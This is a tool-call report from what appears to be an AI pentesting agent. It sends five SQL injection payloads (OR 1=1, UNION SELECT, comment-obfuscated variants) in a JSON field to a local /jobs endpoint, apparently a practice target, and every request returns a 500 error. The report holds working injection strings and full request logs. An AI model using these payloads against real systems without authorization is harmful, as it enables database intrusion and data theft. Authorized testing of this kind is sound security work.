# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3Mu76nHwHSNQxBtpaxtr2guHUfC
- **Identifier**: filter_keyword_probe

## Parameters

### Parsed Parameters (YAML)

``````````yaml
body: '{"job_type":"{{params(p)}}"}'
concurrent: 3
content-type: application/json
delay-seconds: 0
form: {}
fuzztag: true
https: auto
max-body-size: 1024
max-requests: 5
method: POST
query: {}
redirect-times: 3
runtime_id: ef9ca088-e3bc-428a-a65e-e2dcf79e31fc
timeout: 10
url: http://127.0.0.1:8000/jobs
variables:
    p:
        - back-end' OR '1'='1
        - back-end' UNION SELECT 1,2,3,4-- -
        - back-end' AND 1=1-- -
        - back-end' or '1'='1
        - back-end'/**/OR/**/1=1-- -
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 21,
      "duration_ms": 11,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/jobs",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /jobs HTTP/1.1\r\nHost: 127.0.0.1:8000\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/json\r\nContent-Length: 34\r\n\r\n{\"job_type\":\"back-end' OR '1'='1\"}",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 260,
      "request_truncated": false,
      "response": "HTTP/1.1 500 Internal Server Error\r\ndate: Wed, 02 Dec 2026 05:13:48 GMT\r\nserver: uvicorn\r\ncontent-type: text/plain; charset=utf-8\r\nContent-Length: 21\r\n\r\nInternal Server Error",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3468996516.txt",
      "response_preview": "HTTP/1.1 500 Internal Server Error\r\ndate: Wed, 02 Dec 2026 05:13:48 GMT\r\nserver: uvicorn\r\ncontent-type: text/plain; charset=utf-8\r\nContent-Length: 21\r\n\r\nInternal Server Error",
      "response_received": true,
      "response_size": 174,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:8000/jobs"
    },
    {
      "artifact_error": null,
      "body_size": 21,
      "duration_ms": 17,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/jobs",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /jobs HTTP/1.1\r\nHost: 127.0.0.1:8000\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/json\r\nContent-Length: 49\r\n\r\n{\"job_type\":\"back-end' UNION SELECT 1,2,3,4-- -\"}",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 275,
      "request_truncated": false,
      "response": "HTTP/1.1 500 Internal Server Error\r\ndate: Wed, 02 Dec 2026 05:13:48 GMT\r\nserver: uvicorn\r\ncontent-type: text/plain; charset=utf-8\r\nContent-Length: 21\r\n\r\nInternal Server Error",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2500884498.txt",
      "response_preview": "HTTP/1.1 500 Internal Server Error\r\ndate: Wed, 02 Dec 2026 05:13:48 GMT\r\nserver: uvicorn\r\ncontent-type: text/plain; charset=utf-8\r\nContent-Length: 21\r\n\r\nInternal Server Error",
      "response_received": true,
      "response_size": 174,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:8000/jobs"
    },
    {
      "artifact_error": null,
      "body_size": 21,
      "duration_ms": 27,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/jobs",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /jobs HTTP/1.1\r\nHost: 127.0.0.1:8000\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/json\r\nContent-Length: 36\r\n\r\n{\"job_type\":\"back-end' AND 1=1-- -\"}",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 262,
      "request_truncated": false,
      "response": "HTTP/1.1 500 Internal Server Error\r\ndate: Wed, 02 Dec 2026 05:13:48 GMT\r\nserver: uvicorn\r\ncontent-type: text/plain; charset=utf-8\r\nContent-Length: 21\r\n\r\nInternal Server Error",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3711353996.txt",
      "response_preview": "HTTP/1.1 500 Internal Server Error\r\ndate: Wed, 02 Dec 2026 05:13:48 GMT\r\nserver: uvicorn\r\ncontent-type: text/plain; charset=utf-8\r\nContent-Length: 21\r\n\r\nInternal Server Error",
      "response_received": true,
      "response_size": 174,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:8000/jobs"
    },
    {
      "artifact_error": null,
      "body_size": 21,
      "duration_ms": 17,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/jobs",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /jobs HTTP/1.1\r\nHost: 127.0.0.1:8000\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/json\r\nContent-Length: 34\r\n\r\n{\"job_type\":\"back-end' or '1'='1\"}",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 260,
      "request_truncated": false,
      "response": "HTTP/1.1 500 Internal Server Error\r\ndate: Wed, 02 Dec 2026 05:13:48 GMT\r\nserver: uvicorn\r\ncontent-type: text/plain; charset=utf-8\r\nContent-Length: 21\r\n\r\nInternal Server Error",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-81100845.txt",
      "response_preview": "HTTP/1.1 500 Internal Server Error\r\ndate: Wed, 02 Dec 2026 05:13:48 GMT\r\nserver: uvicorn\r\ncontent-type: text/plain; charset=utf-8\r\nContent-Length: 21\r\n\r\nInternal Server Error",
      "response_received": true,
      "response_size": 174,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:8000/jobs"
    },
    {
      "artifact_error": null,
      "body_size": 21,
      "duration_ms": 22,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/jobs",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /jobs HTTP/1.1\r\nHost: 127.0.0.1:8000\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/json\r\nContent-Length: 41\r\n\r\n{\"job_type\":\"back-end'/**/OR/**/1=1-- -\"}",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 267,
      "request_truncated": false,
      "response": "HTTP/1.1 500 Internal Server Error\r\ndate: Wed, 02 Dec 2026 05:13:48 GMT\r\nserver: uvicorn\r\ncontent-type: text/plain; charset=utf-8\r\nContent-Length: 21\r\n\r\nInternal Server Error",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1083064495.txt",
      "response_preview": "HTTP/1.1 500 Internal Server Error\r\ndate: Wed, 02 Dec 2026 05:13:48 GMT\r\nserver: uvicorn\r\ncontent-type: text/plain; charset=utf-8\r\nContent-Length: 21\r\n\r\nInternal Server Error",
      "response_received": true,
      "response_size": 174,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:8000/jobs"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-3196368044.txt",
  "request_completed_count": 5,
  "request_count": 5,
  "request_sent_count": 5,
  "response_received_count": 5,
  "status_code_distribution": {
    "500": 5
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 5 requests, concurrent=3 ===
[info] [1/5] http://127.0.0.1:8000/jobs -> status=500, body=21 bytes, duration=11ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/5] http://127.0.0.1:8000/jobs -> status=500, body=21 bytes, duration=17ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/5] http://127.0.0.1:8000/jobs -> status=500, body=21 bytes, duration=27ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/5] http://127.0.0.1:8000/jobs -> status=500, body=21 bytes, duration=17ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [5/5] http://127.0.0.1:8000/jobs -> status=500, body=21 bytes, duration=22ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-3196368044.txt
[info] === Batch Request Summary ===
Total: 5, Sent: 5, Responses: 5, Filtered: 0, Transport errors: 0
Status distribution: map[500:5]

--- Request #1 ---
URL: http://127.0.0.1:8000/jobs
Path: /jobs
HTTPS: false
Status: 500
Size: 21 bytes
Duration: 11ms
request #1 packet (preview):
POST /jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 34

{"job_type":"back-end' OR '1'='1"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3468996516.txt
Response:
HTTP/1.1 500 Internal Server Error
date: Wed, 02 Dec 2026 05:13:48 GMT
server: uvicorn
content-type: text/plain; charset=utf-8
Content-Length: 21

Internal Server Error

--- Request #2 ---
URL: http://127.0.0.1:8000/jobs
Path: /jobs
HTTPS: false
Status: 500
Size: 21 bytes
Duration: 17ms
request #2 packet (preview):
POST /jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 49

{"job_type":"back-end' UNION SELECT 1,2,3,4-- -"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2500884498.txt
Response:
HTTP/1.1 500 Internal Server Error
date: Wed, 02 Dec 2026 05:13:48 GMT
server: uvicorn
content-type: text/plain; charset=utf-8
Content-Length: 21

Internal Server Error

--- Request #3 ---
URL: http://127.0.0.1:8000/jobs
Path: /jobs
HTTPS: false
Status: 500
Size: 21 bytes
Duration: 27ms
request #3 packet (preview):
POST /jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 36

{"job_type":"back-end' AND 1=1-- -"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3711353996.txt
Response:
HTTP/1.1 500 Internal Server Error
date: Wed, 02 Dec 2026 05:13:48 GMT
server: uvicorn
content-type: text/plain; charset=utf-8
Content-Length: 21

Internal Server Error

--- Request #4 ---
URL: http://127.0.0.1:8000/jobs
Path: /jobs
HTTPS: false
Status: 500
Size: 21 bytes
Duration: 17ms
request #4 packet (preview):
POST /jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 34

{"job_type":"back-end' or '1'='1"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-81100845.txt
Response:
HTTP/1.1 500 Internal Server Error
date: Wed, 02 Dec 2026 05:13:48 GMT
server: uvicorn
content-type: text/plain; charset=utf-8
Content-Length: 21

Internal Server Error

--- Request #5 ---
URL: http://127.0.0.1:8000/jobs
Path: /jobs
HTTPS: false
Status: 500
Size: 21 bytes
Duration: 22ms
request #5 packet (preview):
POST /jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 41

{"job_type":"back-end'/**/OR/**/1=1-- -"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1083064495.txt
Response:
HTTP/1.1 500 Internal Server Error
date: Wed, 02 Dec 2026 05:13:48 GMT
server: uvicorn
content-type: text/plain; charset=utf-8
Content-Length: 21

Internal Server Error

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /jobs | 500 | 21 | 11ms | 
2 | /jobs | 500 | 21 | 17ms | 
3 | /jobs | 500 | 21 | 27ms | 
4 | /jobs | 500 | 21 | 17ms | 
5 | /jobs | 500 | 21 | 22ms | 

[info] multi-packet summary: requests=5, sent=5, responses=5, filtered=0, errors=0, status=map[500:5]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/98_session_20261202_ef9ca/task_react-http1270018000a_simple_sqli_ex-3Mu6w33T/tool_calls/3_do_http_request_filter_keyword_probe/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/98_session_20261202_ef9ca/task_react-http1270018000a_simple_sqli_ex-3Mu6w33T/tool_calls/3_do_http_request_filter_keyword_probe/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/98_session_20261202_ef9ca/task_react-http1270018000a_simple_sqli_ex-3Mu6w33T/tool_calls/3_do_http_request_filter_keyword_probe/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/98_session_20261202_ef9ca/task_react-http1270018000a_simple_sqli_ex-3Mu6w33T/tool_calls/3_do_http_request_filter_keyword_probe/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/98_session_20261202_ef9ca/task_react-http1270018000a_simple_sqli_ex-3Mu6w33T/tool_calls/3_do_http_request_filter_keyword_probe/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/98_session_20261202_ef9ca/task_react-http1270018000a_simple_sqli_ex-3Mu6w33T/tool_calls/3_do_http_request_filter_keyword_probe/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/98_session_20261202_ef9ca/task_react-http1270018000a_simple_sqli_ex-3Mu6w33T/tool_calls/3_do_http_request_filter_keyword_probe/manifest.json)
